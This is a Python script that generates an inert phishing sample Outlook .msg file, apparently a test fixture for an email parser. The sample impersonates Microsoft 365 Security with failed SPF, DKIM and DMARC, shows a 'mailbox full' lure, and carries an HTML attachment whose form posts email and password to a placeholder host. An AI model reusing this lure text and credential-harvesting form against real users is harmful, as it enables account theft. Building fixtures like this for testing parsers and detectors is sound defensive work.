#!/usr/bin/env python3
# scripts/misc/generate_msg_phish_example.py — inert sample for
# examples/email/phishing-rtf-only.msg.
#
# An Outlook message laid out the way older clients write it: 8-bit (ANSI)
# string properties, transport headers with failed SPF / DKIM and a
# different Reply-To, a plain-text body, and an HTML body that exists only
# inside the compressed-RTF property (\fromhtml1 encapsulation, stored in
# the MS-OXRTFCP uncompressed "MELA" form). It carries an HTML attachment
# shaped like a credential-harvesting page. Hosts are .invalid.
#
# Run from the repo root:
#     python scripts/misc/generate_msg_phish_example.py
import pathlib, struct, sys

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
from vba_project_writer import _cfb, NO_STREAM  # noqa: E402

ROOT = pathlib.Path(__file__).resolve().parent.parent.parent
OUT = ROOT / 'examples' / 'email' / 'phishing-rtf-only.msg'


def ansi(s: str) -> bytes:
    return s.encode('cp1252') + b'\0'


def props(header: bytes, entries) -> bytes:
    """Property stream: header, then 16-byte entries (type, id, flags, value)."""
    out = bytearray(header)
    for ptype, pid, value in entries:
        out += struct.pack('<HHI', ptype, pid, 6) + value
    return bytes(out)


HEADERS = (
    'Received: from mail.example.invalid (unknown [203.0.113.45])\r\n'
    '\tby mx.example.com with ESMTP id 4F2A1; Mon, 13 Jan 2025 08:12:00 +0000\r\n'
    'Authentication-Results: mx.example.com; spf=fail smtp.mailfrom=microsoft-secure.example.invalid;\r\n'
    '\tdkim=fail header.d=microsoft-secure.example.invalid; dmarc=fail header.from=microsoft.com\r\n'
    'From: "Microsoft 365 Security" <no-reply@microsoft-secure.example.invalid>\r\n'
    'Reply-To: helpdesk-verify@mailbox.example.invalid\r\n'
    'To: victim@example.com\r\n'
    'Subject: Action required: mailbox storage full\r\n'
    'Date: Mon, 13 Jan 2025 08:11:58 +0000\r\n'
    'Message-ID: <a1b2c3@mail.example.invalid>\r\n'
    'MIME-Version: 1.0\r\n'
    'Content-Type: multipart/alternative; boundary="orig"\r\n'
)

RTF = (
    r'{\rtf1\ansi\ansicpg1252\fromhtml1 \deff0{\fonttbl{\f0\fswiss Arial;}}' '\r\n'
    r'{\*\htmltag19 <html>}{\*\htmltag50 <body>}{\*\htmltag64 <p>}'
    r'\htmlrtf {\htmlrtf0 Your mailbox is 98% full. Messages will stop arriving in 24 hours.}\htmlrtf0 '
    r'{\*\htmltag72 </p>}{\*\htmltag64 <p>}'
    r'{\*\htmltag84 <a href="https://login.example.invalid/owa/auth/verify.aspx?u=victim%40example.com">}'
    r'\htmlrtf {\htmlrtf0 Verify your account now}\htmlrtf0 '
    r'{\*\htmltag92 </a>}{\*\htmltag72 </p>}{\*\htmltag58 </body>}{\*\htmltag27 </html>}}'
).encode('cp1252')

ATTACHMENT = (b'<html><body><form action="https://collect.example.invalid/owa" method="post">'
              b'<input name="email"><input type="password" name="password"></form></body></html>')


def main() -> None:
    rtf_stream = struct.pack('<III', len(RTF) + 12, len(RTF), 0x414C454D) + b'\0\0\0\0' + RTF
    top = props(struct.pack('<8xIIII8x', 1, 1, 1, 1), [
        (0x0003, 0x3FFD, struct.pack('<Q', 1252)),            # PR_MESSAGE_CODEPAGE
        (0x0003, 0x3FDE, struct.pack('<Q', 1252)),            # PR_INTERNET_CPID
        (0x0040, 0x0E06, struct.pack('<Q', 133810135180000000)),
    ])
    root_streams = [
        ('__properties_version1.0', top),
        ('__substg1.0_001A001E', ansi('IPM.Note')),
        ('__substg1.0_0037001E', ansi('Action required: mailbox storage full')),
        ('__substg1.0_0C1A001E', ansi('Microsoft 365 Security')),
        ('__substg1.0_0C1F001E', ansi('no-reply@microsoft-secure.example.invalid')),
        ('__substg1.0_0E04001E', ansi('victim@example.com')),
        ('__substg1.0_007D001E', ansi(HEADERS)),
        ('__substg1.0_1000001E', ansi('Your mailbox is 98% full. Verify your account now: '
                                      'https://login.example.invalid/owa/auth/verify.aspx')),
        ('__substg1.0_10090102', rtf_stream),
    ]
    recip = [('__properties_version1.0', props(b'\0' * 8, [])),
             ('__substg1.0_3001001E', ansi('victim@example.com')),
             ('__substg1.0_3003001E', ansi('victim@example.com'))]
    attach = [('__properties_version1.0', props(b'\0' * 8, [])),
              ('__substg1.0_3707001E', ansi('Mailbox-Verification.html')),
              ('__substg1.0_37010102', ATTACHMENT)]

    # Root → first child; siblings chain through rsib. Storages point
    # their child at their own first stream.
    entries = [('Root Entry', 5, b'', 1, NO_STREAM)]
    top_level = [(n, 2, d, []) for n, d in root_streams] + \
                [('__recip_version1.0_#00000000', 1, b'', recip), ('__attach_version1.0_#00000000', 1, b'', attach)]
    idx = 1
    layout = []
    for name, typ, data, kids in top_level:
        layout.append((idx, name, typ, data, kids)); idx += 1
    child_start = idx
    for k, (i, name, typ, data, kids) in enumerate(layout):
        rsib = layout[k + 1][0] if k + 1 < len(layout) else NO_STREAM
        child = NO_STREAM
        if kids:
            child = child_start
            child_start += len(kids)
        entries.append((name, typ, data, child, rsib))
    for i, name, typ, data, kids in layout:
        for j, (kn, kd) in enumerate(kids):
            entries.append((kn, 2, kd, NO_STREAM, len(entries) + 1 if j + 1 < len(kids) else NO_STREAM))
    OUT.write_bytes(_cfb(entries))
    sys.stdout.write(f'Wrote {OUT}  ({OUT.stat().st_size} bytes)\n')


if __name__ == '__main__':
    main()
